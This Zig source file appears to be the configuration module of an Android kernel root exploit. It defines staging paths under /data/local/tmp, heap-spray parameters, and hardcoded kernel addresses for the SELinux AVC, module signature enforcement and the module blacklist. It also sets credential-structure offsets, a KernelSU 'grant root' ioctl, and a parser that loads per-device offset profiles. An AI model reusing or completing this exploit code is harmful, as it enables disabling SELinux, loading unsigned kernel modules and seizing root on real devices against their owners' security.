const std = @import("std");
const sys = @import("sys.zig");

pub const TR_PATH = "/sys/kernel/tracing";
pub const WORKDIR = "/data/local/tmp";
pub const PATCHED_KO = "/data/local/tmp/x70-patched.ko";
pub const STAGED_KSUD = "/data/local/tmp/x70-ksud";
pub const CFG_PATH = "/data/local/tmp/x70.cfg";
pub const GO_FLAG = "/data/local/tmp/go.flag";
pub const OUT_FINAL = "/data/local/tmp/x70.out";
pub const OUT_EXEC = "/data/local/tmp/x70.exec.out";
pub const OUT_SH = "/data/local/tmp/x70.sh.out";
pub const OUT_KSU = "/data/local/tmp/x70.ksu.out";

pub const DEFAULT_PROFILE = "profile";
pub const DEFAULT_KO = "ksu.ko";
pub const DEFAULT_SYMS = "syms";
pub const DEFAULT_KSUD = "ksud";

pub const SPRAY_LEN = 1664;
pub const SPRAY_PAIRS = 24;
pub const TRACE_BUF_BYTES = 16 << 20;
pub const AVC_THRESHOLD_HIGH: u32 = 1048576;
pub const AVC_MAX_CAND = 16;
pub const CHILD_HELLO: u32 = 0x9941cce1;

pub const KSU_MAGIC1: u64 = 0xdeadbeef;
pub const KSU_MAGIC2: u64 = 0xcafebabe;
pub const KSU_IOCTL_GRANT_ROOT: c_ulong = 0x4b01;

pub const Profile = struct {
    worker_link: u64 = 0xffffffc008e9dfb0,
    worker_link_alt: [4]u64 = .{ 0, 0, 0, 0 },
    n_worker_link_alt: usize = 0,
    kaslr_idx: u32 = 2288,
    dev_evbit: u32 = 40,
    dev_swbit: u32 = 200,
    dev_sw: u32 = 464,
    dev_num_vals: u32 = 1520,
    dev_max_vals: u32 = 1524,
    dev_vals: u32 = 1528,
    cred_req: u64 = 176,
    blob_req_min: u64 = 24,
    blob_req_max: u64 = 32,
    avc_req: u64 = 72,
    trace_layout: u32 = 0,
    cred_site_low21: u64 = 0,
    blob_site_low21: u64 = 0,
    avc_site_low21: u64 = 0xecc60,
    selinux_avc: u64 = 0xffffffc00a6fc620,
    sig_enforce: u64 = 0xffffffc00a45dc60,
    module_blacklist: u64 = 0xffffffc00a6d0ad8,
    cred_euid_off: u32 = 0x10,
    cred_cap1: u32 = 0x36,
    cred_cap2: u32 = 0x3a,
    cred_cap3: u32 = 0x3e,
    cred_fsuid_off: u32 = 0x1c,
    min_pairs: usize = 1,
    have_slide: bool = false,
    slide: u64 = 0,
};

fn parseNum(comptime T: type, s: []const u8) !T {
    return std.fmt.parseInt(T, s, 0) catch error.BadProfile;
}

pub fn loadProfile(path: [*:0]const u8, p: *Profile) !void {
    const data = sys.readFileAlloc(path) orelse return error.ReadFailed;
    defer sys.allocator.free(data);

    var lines = std.mem.splitScalar(u8, data, '\n');
    while (lines.next()) |raw_line| {
        const line = std.mem.trim(u8, raw_line, " \t\r\n");
        if (line.len == 0 or line[0] == '#') continue;
        const eq = std.mem.indexOfScalar(u8, line, '=') orelse continue;
        const key = std.mem.trim(u8, line[0..eq], " \t");
        const val = std.mem.trim(u8, line[eq + 1 ..], " \t");

        if (std.mem.eql(u8, key, "worker_link")) p.worker_link = try parseNum(u64, val) else if (std.mem.eql(u8, key, "worker_link_alt")) {
            p.n_worker_link_alt = 0;
            var parts = std.mem.splitScalar(u8, val, ',');
            while (parts.next()) |part0| {
                const part = std.mem.trim(u8, part0, " \t");
                if (part.len == 0) continue;
                if (p.n_worker_link_alt >= p.worker_link_alt.len) break;
                p.worker_link_alt[p.n_worker_link_alt] = try parseNum(u64, part);
                p.n_worker_link_alt += 1;
            }
        } else if (std.mem.eql(u8, key, "kaslr_idx")) p.kaslr_idx = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_evbit")) p.dev_evbit = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_swbit")) p.dev_swbit = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_sw")) p.dev_sw = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_num_vals")) p.dev_num_vals = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_max_vals")) p.dev_max_vals = try parseNum(u32, val) else if (std.mem.eql(u8, key, "dev_vals")) p.dev_vals = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_req")) p.cred_req = try parseNum(u64, val) else if (std.mem.eql(u8, key, "blob_req_min")) p.blob_req_min = try parseNum(u64, val) else if (std.mem.eql(u8, key, "blob_req_max")) p.blob_req_max = try parseNum(u64, val) else if (std.mem.eql(u8, key, "avc_req")) p.avc_req = try parseNum(u64, val) else if (std.mem.eql(u8, key, "trace_layout")) p.trace_layout = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_site_low21")) p.cred_site_low21 = (try parseNum(u64, val)) & 0x1fffff else if (std.mem.eql(u8, key, "blob_site_low21")) p.blob_site_low21 = (try parseNum(u64, val)) & 0x1fffff else if (std.mem.eql(u8, key, "avc_site_low21")) p.avc_site_low21 = (try parseNum(u64, val)) & 0x1fffff else if (std.mem.eql(u8, key, "selinux_avc")) p.selinux_avc = try parseNum(u64, val) else if (std.mem.eql(u8, key, "sig_enforce")) p.sig_enforce = try parseNum(u64, val) else if (std.mem.eql(u8, key, "module_blacklist")) p.module_blacklist = try parseNum(u64, val) else if (std.mem.eql(u8, key, "cred_euid_off")) p.cred_euid_off = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_cap1")) p.cred_cap1 = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_cap2")) p.cred_cap2 = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_cap3")) p.cred_cap3 = try parseNum(u32, val) else if (std.mem.eql(u8, key, "cred_fsuid_off")) p.cred_fsuid_off = try parseNum(u32, val) else if (std.mem.eql(u8, key, "min_pairs")) p.min_pairs = try parseNum(usize, val) else if (std.mem.eql(u8, key, "slide")) {
            p.slide = try parseNum(u64, val);
            p.have_slide = true;
        } else {
            sys.log("[-] unknown profile key: {s}\n", .{key});
            return error.BadProfile;
        }
    }
}
